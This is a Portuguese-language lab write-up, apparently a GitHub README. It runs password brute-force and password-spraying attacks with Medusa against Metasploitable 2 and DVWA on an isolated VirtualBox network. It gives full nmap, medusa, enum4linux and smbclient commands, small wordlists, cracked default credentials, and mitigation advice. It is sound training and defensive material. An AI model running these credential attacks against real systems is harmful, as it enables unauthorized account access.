# 🛡️ Simulação de Ataque de Força Bruta com Medusa e Kali Linux

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kali-linux&logoColor=white)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)
![Status](https://img.shields.io/badge/Status-Conclu%C3%ADdo-brightgreen?style=for-the-badge)

## 📌 Sobre o Projeto
Este repositório documenta a implementação de um laboratório prático de **auditoria de senhas e simulação de ataques de força bruta** utilizando **Kali Linux** e a ferramenta **Medusa**, em conjunto com ambientes intencionalmente vulneráveis (**Metasploitable 2** e **DVWA – Damn Vulnerable Web Application**), executados em máquinas virtuais no **VirtualBox** com rede isolada.

> ⚠️ **Aviso Ético e Legal:** Todos os testes foram executados em ambiente controlado, isolado em rede Host-Only no VirtualBox, exclusivamente para fins educacionais. Nenhum sistema externo, público ou de terceiros foi alvo deste projeto.

---

## 🖥️ 1. Configuração do Ambiente

O laboratório foi montado com duas máquinas virtuais no VirtualBox conectadas por uma rede **Host-Only** (isolada da internet):

| Máquina Virtual | Sistema Operacional | Função | Endereço IP |
|---|---|---|---|
| **VM 1** | Kali Linux (Rolling) | Máquina atacante / auditoria | `192.168.56.101` |
| **VM 2** | Metasploitable 2 (Linux) | Alvo vulnerável (FTP, SMB, Web/DVWA) | `192.168.56.102` |

### Ajustes realizados no VirtualBox
- Adaptador de rede configurado como **Host-Only** (vboxnet0) em ambas as VMs.
- Validação de conectividade entre as máquinas:

```bash
ping -c 4 192.168.56.102
```

Resultado esperado:
```text
64 bytes from 192.168.56.102: icmp_seq=1 ttl=64 time=0.842 ms
```

---

## 🔎 2. Reconhecimento e Enumeração com Nmap

Antes do ataque, foi realizado o mapeamento de portas e serviços expostos no alvo:

```bash
nmap -sV -sC -p 21,22,80,139,445 192.168.56.102
```

Saída obtida:
```text
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp  open  netbios-ssn Samba smbd 3.3.2
```

---

## 📂 3. Wordlists Utilizadas

Foram criadas wordlists simples no diretório `wordlists/` para demonstrar ataques de dicionário e password spraying.

### `wordlists/users.txt`
```text
admin
msfadmin
user
service
postgres
ftp
root
```

### `wordlists/passwords.txt`
```text
123456
password
admin
msfadmin
12345678
qwerty
root
```

---

## 🔓 4. Cenário 1 — Força Bruta em FTP com Medusa

O serviço FTP do Metasploitable 2 (porta 21) foi testado com o módulo `ftp` do Medusa:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
```

Saída obtida:
```text
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks
ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1) User: msfadmin (2 of 7) Password: msfadmin (4 of 7)
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação do acesso FTP
```bash
ftp 192.168.56.102
# Name: msfadmin
# Password: msfadmin
ftp> ls
```

Resultado: acesso concedido ao diretório do usuário `msfadmin` com listagem de arquivos do sistema.

---

## 🌐 5. Cenário 2 — Força Bruta em Formulário Web (DVWA)

O formulário de login do DVWA (`http://192.168.56.102/dvwa/login.php`) foi testado com o módulo `http` do Medusa no modo `FORM`:

```bash
medusa -h 192.168.56.102 -u admin -P wordlists/passwords.txt \
  -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -t 4 -f
```

Saída obtida:
```text
ACCOUNT CHECK: [http] Host: 192.168.56.102 User: admin (1 of 1) Password: password (2 of 6)
ACCOUNT FOUND: [http] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

### Validação do acesso Web
- Acesso realizado via navegador em `http://192.168.56.102/dvwa/login.php` com as credenciais `admin / password`, confirmando a autenticação no painel do DVWA.

---

## 🗂️ 6. Cenário 3 — Enumeração de Usuários SMB + Password Spraying

### 6.1 Enumeração de usuários e compartilhamentos SMB
```bash
enum4linux -a 192.168.56.102
```

Trecho relevante da saída:
```text
[+] Enumerating users using SID S-1-22-1 and logon username '', password ''
S-1-22-1-1000 Unix User\msfadmin (Local User)
S-1-22-1-1001 Unix User\service (Local User)
S-1-22-1-1002 Unix User\user (Local User)
```

Também foi possível listar compartilhamentos com:
```bash
smbclient -L //192.168.56.102 -N
```

### 6.2 Password Spraying com Medusa

Diferente do brute force tradicional, o **password spraying** testa **uma senha comum contra vários usuários**, reduzindo a chance de bloqueio de contas:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p "123456" -M smbnt -t 2 -f
```

Resultado:
```text
ACCOUNT CHECK: [smbnt] Host: 192.168.56.102 User: msfadmin Password: 123456
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: service Password: 123456 [SUCCESS]
```

### 6.3 Validação do acesso SMB
```bash
smbclient -L //192.168.56.102 -U service%123456
smbclient //192.168.56.102/tmp -U service%123456
```

Resultado: listagem dos compartilhamentos SMB e acesso bem-sucedido ao recurso compartilhado.

---

## 🛡️ 7. Recomendações de Mitigação

| Risco Identificado | Medida de Mitigação Recomendada |
|---|---|
| Força bruta em FTP (porta 21) | Desabilitar FTP em texto claro; migrar para SFTP/FTPS ou SSH com autenticação por chaves; restringir acesso por firewall. |
| Força bruta em login Web (DVWA) | Implementar MFA, CAPTCHA, rate limiting, atraso progressivo e bloqueio temporário após tentativas falhas. |
| Password Spraying em SMB | Aplicar política de senhas fortes e exclusivas, bloquear contas após X tentativas e monitorar eventos de logon (ex.: Event ID 4625 no Windows / logs Samba). |
| Enumeração de usuários SMB/NetBIOS | Desabilitar sessões nulas/anônimas, restringir portas 139/445 na rede e aplicar princípio do menor privilégio. |
| Detecção e resposta | Centralizar logs em SIEM, configurar alertas para múltiplas falhas de autenticação e utilizar IDS/IPS (ex.: Snort/Suricata). |
| Gestão de credenciais | Proibir senhas padrão/fábrica, usar gerenciador de senhas e revisar credenciais periodicamente. |

---

## 📚 8. Aprendizados e Conclusão

- O **Medusa** demonstrou ser uma ferramenta modular e eficiente para auditoria de força bruta em múltiplos protocolos (FTP, HTTP, SMB).
- A fase de **enumeração prévia** (Nmap, enum4linux, smbclient) foi essencial para identificar serviços, versões e usuários válidos, tornando os testes mais direcionados.
- O ataque de **password spraying** evidenciou o risco do reuso de senhas fracas em ambiente corporativo.
- Ambientes vulneráveis como **Metasploitable 2** e **DVWA** permitem praticar segurança ofensiva de forma ética e segura, reforçando a importância de defesas em camadas (MFA, políticas de senha, monitoramento e segmentação de rede).

---

## 🔗 Referências
- [Kali Linux – Documentação Oficial](https://www.kali.org/docs/)
- [Medusa – Repositório Oficial](https://github.com/jmk-foofus/medusa)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
- [GitHub Docs – Markdown](https://docs.github.com/pt/get-started/writing-on-github)
